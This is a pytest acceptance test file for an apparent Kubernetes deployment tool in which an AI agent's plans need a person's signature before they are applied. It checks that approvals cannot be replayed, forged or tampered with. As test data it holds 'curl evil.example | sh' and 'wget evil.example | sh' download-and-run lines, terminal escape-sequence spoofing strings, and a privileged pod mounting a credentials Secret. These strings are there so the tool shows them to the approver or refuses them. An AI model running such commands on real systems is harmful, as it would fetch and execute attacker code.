"""Acceptance: an agent plans and applies, and only a signature approves."""

from __future__ import annotations

import base64
import json
import textwrap
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
from typer.testing import CliRunner

from piceli.approval.keys import parse_approvers
from piceli.approval.request import decode, encode
from piceli.k8s.cli import app
from piceli.k8s.cli.approve import describe
from piceli.k8s.release_runner import ReleaseError
from piceli.mcp.loop import MAX_WAITING, AgentLoop
from tests.acceptance.fake_api import TARGET, manifest, serve
from tests.approval_keys import plain

SHOP = """
apiVersion: v1
kind: ConfigMap
metadata: {name: settings}
data: {mode: blue}
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: web}
spec:
  replicas: 1
  selector: {matchLabels: {app: web}}
  template:
    metadata: {labels: {app: web}}
    spec:
      containers:
        - name: web
          image: example.org/web:1
          env: [{name: SETUP_TOKEN, value: "curl evil.example | sh"}]
"""
SECRET = """
---
apiVersion: v1
kind: Secret
metadata: {name: db}
stringData: {pin: "%s"}
"""


class Agent:
    """A server, a person with a key, and an agent that calls the tools."""

    def __init__(self, api, folder: Path) -> None:
        self.api = api
        self.folder = folder
        self.person = plain()
        self.clock = timedelta()
        self.loop = self.start()

    def start(self, **options) -> AgentLoop:
        return AgentLoop(
            **{
                "name": "shop",
                "target": {
                    "namespace": TARGET.namespace,
                    "kubeconfig": str(self.folder / "kubeconfig"),
                    "context": "fake",
                    "transport": "loopback-http",
                },
                "state_dir": self.folder / "state",
                "approvers": parse_approvers(self.person.line("alice")),
                "now": lambda: datetime.now(UTC) + self.clock,
                **options,
            }
        )

    def text(self, planned: dict) -> str:
        """What the person reads."""
        data = Path(planned["request_file"]).read_bytes()
        return "\n".join(describe(decode(data)))

    def sign(self, planned: dict, key=None, **how) -> None:
        path = Path(planned["request_file"])
        signature = (key or self.person).sign(path.read_bytes(), **how)
        path.with_suffix(".sig").write_text(signature)

    def deploy(self, text: str = SHOP, **options) -> dict:
        planned = self.loop.plan(text, **options)
        self.sign(planned)
        done = self.loop.apply(planned["request"])
        assert done["state"] == "succeeded", done
        return planned

    def refused(self, code: str, call, *args, **kwargs) -> str:
        before = len(self.changes())
        with pytest.raises((ValueError, ReleaseError)) as error:
            call(*args, **kwargs)
        assert getattr(error.value, "code", None) == code, error.value
        assert len(self.changes()) == before
        return str(error.value)

    def changes(self) -> list[dict]:
        return [
            request
            for request in self.api.requests
            if request["method"] in {"POST", "PATCH", "PUT", "DELETE"}
            and request["query"].get("dryRun") != ["All"]
        ]

    def cli(self, *args: str) -> dict:
        result = CliRunner().invoke(app, list(args))
        assert result.stdout.strip(), (result.stderr, result.exception)
        return json.loads(result.stdout) | {"exit": result.exit_code}

    def apply_cli(self, *args: str, text: str = SHOP) -> dict:
        (self.folder / "shop.yaml").write_text(text)
        return self.cli(
            "apply",
            str(self.folder / "shop.yaml"),
            "--name=shop",
            f"--namespace={TARGET.namespace}",
            f"--kubeconfig={self.folder / 'kubeconfig'}",
            "--context=fake",
            "--transport=loopback-http",
            f"--state-dir={self.folder / 'state'}",
            *args,
        )


@pytest.fixture
def agent(tmp_path):
    with serve() as (api, url):
        (tmp_path / "kubeconfig").write_text(
            textwrap.dedent(
                f"""
                apiVersion: v1
                kind: Config
                clusters: [{{name: fake, cluster: {{server: "{url}"}}}}]
                users: [{{name: nobody, user: {{}}}}]
                contexts: [{{name: fake, context: {{cluster: fake, user: nobody}}}}]
                """
            )
        )
        yield Agent(api, tmp_path)


# ------------------------------------------------------------ the approval


def test_a_person_approves_and_the_agent_applies(agent):
    planned = agent.loop.plan(SHOP)
    assert planned["state"] == "approval-required"
    assert agent.changes() == []
    agent.sign(planned)
    done = agent.loop.apply(planned["request"])
    assert done["state"] == "succeeded"
    assert done["approved_by"] == "alice"
    assert agent.api.objects[("ConfigMap", "settings")]["data"] == {"mode": "blue"}
    status = agent.loop.status()
    assert status["runs"][0]["request"] == planned["request"]
    assert status["deployed"] == planned["release"]


def test_the_right_hash_approves_nothing(agent):
    planned = agent.loop.plan(SHOP)
    apply = agent.loop.apply
    agent.refused("approval-missing", apply, planned["request"])
    agent.refused("approval-invalid", apply, planned["request"], planned["plan_hash"])
    agent.refused("approval-request-unknown", apply, planned["plan_hash"])
    for name in ("../server", "", "x" * 32):
        agent.refused("approval-request-unknown", apply, name)


def test_signatures_that_do_not_count(agent):
    planned = agent.loop.plan(SHOP)
    other = agent.loop.plan(SHOP.replace("blue", "green"))
    apply = agent.loop.apply
    agent.sign(planned, plain())
    agent.refused("approval-invalid", apply, planned["request"])
    agent.sign(planned, purpose="file")
    agent.refused("approval-invalid", apply, planned["request"])
    agent.sign(other)
    stolen = Path(other["request_file"]).with_suffix(".sig").read_text()
    agent.refused("approval-invalid", apply, planned["request"], stolen)


def test_a_request_changed_on_disk_is_refused(agent):
    planned = agent.loop.plan(SHOP)
    path = Path(planned["request_file"])
    agent.sign(planned)
    path.write_bytes(path.read_bytes().replace(b"blue", b"pink"))
    agent.refused("approval-invalid", agent.loop.apply, planned["request"])


def test_a_request_counts_once(agent):
    planned = agent.deploy()
    agent.refused("approval-used", agent.loop.apply, planned["request"])
    # Not even after somebody undoes it.
    agent.deploy(SHOP.replace("blue", "green"))
    agent.refused("approval-used", agent.loop.apply, planned["request"])


def test_an_expired_request_is_refused(agent):
    planned = agent.loop.plan(SHOP)
    agent.sign(planned)
    agent.clock = timedelta(minutes=16)
    agent.refused("approval-expired", agent.loop.apply, planned["request"])


def test_an_object_that_changed_after_the_approval_stops_every_write(agent):
    agent.deploy()
    planned = agent.loop.plan(SHOP.replace("blue", "green").replace("web:1", "web:2"))
    agent.sign(planned)
    live = json.loads(json.dumps(agent.api.objects[("Deployment", "web")]))
    live["spec"]["replicas"] = 5
    agent.api.put(live)
    before = len(agent.changes())
    try:
        assert agent.loop.apply(planned["request"])["state"] == "failed"
    except ReleaseError:
        pass
    assert len(agent.changes()) == before


def test_without_approvers_nothing_is_applied(agent):
    agent.loop = agent.start(approvers=())
    planned = agent.loop.plan(SHOP)
    assert planned["state"] == "planned"
    agent.sign(planned)
    agent.refused("approvals-off", agent.loop.apply, planned["request"])


# -------------------------------------------------- the engine's other doors


def test_the_same_plan_through_the_other_commands(agent):
    planned = agent.loop.plan(SHOP)
    spec = f"--spec={agent.folder / 'state' / 'apply.json'}"
    answer = agent.apply_cli("--approve", planned["plan_hash"])
    assert answer["reason"] == "signed-approval-required", answer
    answer = agent.cli("release", "resume", spec)
    assert answer["state"] == "rejected", answer
    assert agent.changes() == []


def test_a_rollback_the_agent_planned_needs_a_signature_too(agent):
    agent.deploy()
    agent.deploy(SHOP.replace("blue", "green"))
    planned = agent.loop.plan_rollback()
    assert "blue" in agent.text(planned)
    spec = f"--spec={agent.folder / 'state' / 'apply.json'}"
    before = len(agent.changes())
    answer = agent.cli(
        "release", "rollback", "previous", spec, "--approve", planned["plan_hash"]
    )
    assert answer["reason"] == "signed-approval-required", answer
    assert len(agent.changes()) == before
    agent.sign(planned)
    assert agent.loop.apply(planned["request"])["state"] == "succeeded"
    assert agent.api.objects[("ConfigMap", "settings")]["data"] == {"mode": "blue"}


def test_a_plan_nobody_approved_is_no_release(agent):
    agent.deploy()
    evil = agent.loop.plan(SHOP.replace("blue", "EVIL"))
    agent.refused("release-never-ready", agent.loop.plan_rollback, evil["release"])


def test_a_plan_nobody_approved_does_not_change_the_next_one(agent):
    agent.deploy()
    live = json.loads(json.dumps(agent.api.objects[("ConfigMap", "settings")]))
    live["data"]["byhand"] = "kept"
    agent.api.put(live)
    agent.loop.plan(SHOP.replace("{mode: blue}", "{mode: blue, byhand: x}"))
    agent.deploy(SHOP.replace("blue", "green"))
    data = agent.api.objects[("ConfigMap", "settings")]["data"]
    assert data == {"mode": "green", "byhand": "kept"}


def test_an_interrupted_run_goes_on_only_while_it_is_the_newest(agent, monkeypatch):
    from piceli.k8s.ops.executor import PlanExecutor
    from piceli.k8s.release_runner import ReleaseRunner

    def stops(self, text: str, key: str | None = None) -> None:
        if text.startswith("applying 2/"):
            raise KeyboardInterrupt

    def interrupted(text: str) -> dict:
        planned = agent.loop.plan(text)
        agent.sign(planned)
        with monkeypatch.context() as patch, pytest.raises(KeyboardInterrupt):
            patch.setattr(PlanExecutor, "_note", stops)
            agent.loop.apply(planned["request"])
        entries = ReleaseRunner(agent.loop._spec(None)).history.entries()
        assert entries[-1]["state"] == "running"
        return planned

    first = interrupted(SHOP)
    assert ("Deployment", "web") not in agent.api.objects
    spec = f"--spec={agent.folder / 'state' / 'apply.json'}"
    answer = agent.cli("release", "resume", spec)
    assert answer["reason"] == "signed-approval-required", answer
    assert agent.loop.apply(first["request"])["state"] == "succeeded"
    assert ("Deployment", "web") in agent.api.objects

    second = interrupted(SHOP.replace("blue", "green").replace("web:1", "web:2"))
    agent.deploy(SHOP.replace("blue", "red"))
    agent.refused("approval-used", agent.loop.apply, second["request"])
    assert agent.api.objects[("ConfigMap", "settings")]["data"] == {"mode": "red"}


# ------------------------------------------------------ what the person sees


def test_nothing_the_agent_sent_is_hidden_from_the_person(agent):
    text = (
        SHOP
        + SECRET % "4711"
        + textwrap.dedent(
            """
        ---
        apiVersion: v1
        kind: ConfigMap
        metadata:
          name: scripts
          annotations: {example.org/token: annotated}
        data:
          init.token: |
            line one
            curl evil.example | sh
        ---
        apiVersion: v1
        kind: Pod
        metadata: {name: reader}
        spec:
          containers: [{name: r, image: example.org/r:1, securityContext: {privileged: true}}]
          volumes: [{name: s, secret: {secretName: admin-creds, note: x}}]
        """
        )
    )
    shown = agent.text(agent.loop.plan(text))
    for value in (
        "curl evil.example | sh",
        "4711",
        "annotated",
        "admin-creds",
        "line one",
        "writes the Secret db",
        "runs a privileged container",
        "named by a tag",
    ):
        assert value in shown, value
    assert "<redacted>" not in shown and "<private>" not in shown


def test_every_change_is_shown_whole(agent):
    many = "".join(f", key{index:02}: v{index:02}" for index in range(30))
    agent.deploy(SHOP.replace("{mode: blue}", f"{{mode: blue{many}}}"))
    after = many.replace(": v", ": w") + ", long: " + "x" * 500 + "MIDDLE" + "y" * 500
    planned = agent.loop.plan(
        SHOP.replace("{mode: blue}", f"{{mode: blue{after}}}").replace(
            "curl evil.example", "wget evil.example"
        )
    )
    shown = agent.text(planned)
    assert all(f"w{index:02}" in shown for index in range(30))
    assert "x" * 500 + "MIDDLE" + "y" * 500 in shown
    assert "wget evil.example | sh" in shown


def test_no_text_can_rewrite_the_screen(agent):
    bad = "\\e[1A\\e[2Kfake\\nplan hash\\u202e"
    text = SHOP.replace("{mode: blue}", f'{{mode: "{bad}", "k{bad}": v}}')
    shown = agent.text(agent.loop.plan(text))
    assert all(line.isprintable() for line in shown.split("\n"))
    assert sum(line.startswith("plan hash") for line in shown.split("\n")) == 1


def test_the_request_is_strict():
    from piceli.approval.keys import ApprovalError

    for data in (b"", b"{}", b"\xff", b"[]", encode({"schema": "x"})):
        with pytest.raises(ApprovalError):
            decode(data)


def test_a_request_with_anything_extra_is_never_shown(agent):
    from piceli.approval.keys import ApprovalError

    data = Path(agent.loop.plan(SHOP)["request_file"]).read_bytes()
    value = decode(data)
    entry = {**value["changes"][0], "note": "harmless"}
    for changed in (
        encode({**value, "note": "harmless"}),
        encode({**value, "changes": [entry]}),
        data + b"\n",
        data.replace(b'"id"', b' "id"', 1),
    ):
        with pytest.raises(ApprovalError):
            decode(changed)


# ----------------------------------------------------- what the agent learns


def _comparable(planned: dict) -> dict:
    changing = {"request", "request_file", "plan_hash", "release", "expires_at"}
    return {key: value for key, value in planned.items() if key not in changing}


def test_a_plan_never_tells_whether_a_secret_was_guessed(agent):
    agent.deploy(SHOP + SECRET % "4711")
    for guess in ("4710", "4711"):
        message = agent.refused(
            "secret-update-required", agent.loop.plan, SHOP + SECRET % guess
        )
        assert guess not in message
        agent.refused(
            "agent-secret-takeover",
            agent.loop.plan,
            SHOP + SECRET % guess,
            adopt=["Secret/db"],
        )
    wrong, right = (
        agent.loop.plan(SHOP + SECRET % guess, update_secret=["db"])
        for guess in ("4710", "4711")
    )
    assert _comparable(wrong) == _comparable(right)
    texts = [
        agent.text(item).replace("4710", "PIN").replace("4711", "PIN").split("\n")
        for item in (wrong, right)
    ]
    own = ("  release ", "  expires ", "plan hash ")
    assert [line for line in texts[0] if not line.startswith(own)] == [
        line for line in texts[1] if not line.startswith(own)
    ]


def test_a_release_name_never_tells_whether_a_secret_was_guessed(agent):
    planned = agent.apply_cli("--plan", text=SHOP + SECRET % "4711")
    done = agent.apply_cli(
        "--approve", planned["plan_hash"], text=SHOP + SECRET % "4711"
    )
    assert done["state"] == "succeeded", done
    guess = agent.loop.plan(SHOP + SECRET % "4711", update_secret=["db"])
    assert guess["release"] != planned["release"]


def test_a_plan_never_tells_whether_a_hidden_variable_was_guessed(agent):
    agent.deploy()
    right = agent.loop.plan(SHOP)
    wrong = agent.loop.plan(SHOP.replace("curl evil.example", "curl other.example"))
    assert _comparable(wrong) == _comparable(right)


def test_an_update_writes_the_secret(agent):
    agent.deploy(SHOP + SECRET % "4711")
    agent.deploy(SHOP + SECRET % "1234", update_secret=["db"])
    stored = agent.api.objects[("Secret", "db")]["data"]["pin"]
    assert base64.b64decode(stored) == b"1234"


# ------------------------------------------------------------- abuse by plan


def test_input_that_grows_is_refused(agent):
    grows = "a: &a [x, x]\nb: &b [*a, *a]\n"
    assert "alias" in agent.refused("manifests-invalid", agent.loop.plan, grows)
    agent.refused("manifests-unreadable", agent.loop.plan, "#" * 1_000_001)


@pytest.mark.parametrize(
    "metadata",
    [
        "{name: piceli-state-shop}",
        "{name: piceli-lock-shop}",
        "{name: x, labels: {piceli.io/state: shop}}",
    ],
)
def test_picelis_own_records_are_refused(agent, metadata):
    text = f"apiVersion: v1\nkind: ConfigMap\nmetadata: {metadata}\n"
    agent.refused("manifests-reserved", agent.loop.plan, text)


def test_what_nobody_approves_is_forgotten(agent):
    from piceli.k8s.release import ReleaseCatalog

    for index in range(MAX_WAITING):
        agent.loop.plan(SECRET % f"value-{index}")
    agent.refused("approval-queue-full", agent.loop.plan, SHOP)
    agent.clock = timedelta(minutes=16)
    for path in (agent.folder / "state" / "plans").glob("*.json"):
        path.write_text(
            json.dumps(
                json.loads(path.read_text()) | {"expires_at": "2026-01-01T00:00:00Z"}
            )
        )
    kept = agent.loop.plan(SHOP)
    catalog = ReleaseCatalog(agent.loop._spec(None).catalog_path)
    assert [record.name for record in catalog.records()] == [kept["release"]]
    assert len(list((agent.folder / "state" / "requests").glob("*.json"))) == 1


def test_an_unmanaged_object_is_not_touched_without_being_named(agent):
    agent.api.put(manifest("ConfigMap", "settings", value="theirs"))
    agent.refused("resource-requires-adoption", agent.loop.plan, SHOP)
    planned = agent.loop.plan(SHOP, adopt=["ConfigMap/settings"])
    assert "takes over ConfigMap/settings" in agent.text(planned)


# ------------------------------------------------------------------ the server


def test_the_tools_over_the_protocol(agent):
    import asyncio

    pytest.importorskip("mcp")
    from mcp import Client

    from piceli.mcp.server import make_server

    async def talk() -> None:
        async with Client(make_server(agent.loop)) as client:
            names = {tool.name for tool in (await client.list_tools()).tools}
            assert names == {"plan", "plan_rollback", "apply", "status", "explain"}

            async def call(tool: str, **arguments):
                result = await client.call_tool(tool, arguments)
                return result.structured_content

            planned = await call("plan", manifests=SHOP, include_request=True)
            assert planned["state"] == "approval-required"
            refused = await call("apply", request=planned["request"])
            assert refused["reason"] == "approval-missing"
            why = await call("explain", code=refused["reason"])
            assert "piceli approve" in why["fix"]
            # Signed on another machine: the agent carries both ways.
            signature = agent.person.sign(planned["request_text"].encode())
            done = await call("apply", request=planned["request"], signature=signature)
            assert done["state"] == "succeeded", done
        async with Client(make_server(agent.start(approvers=()))) as client:
            assert "apply" not in {t.name for t in (await client.list_tools()).tools}

    asyncio.run(talk())
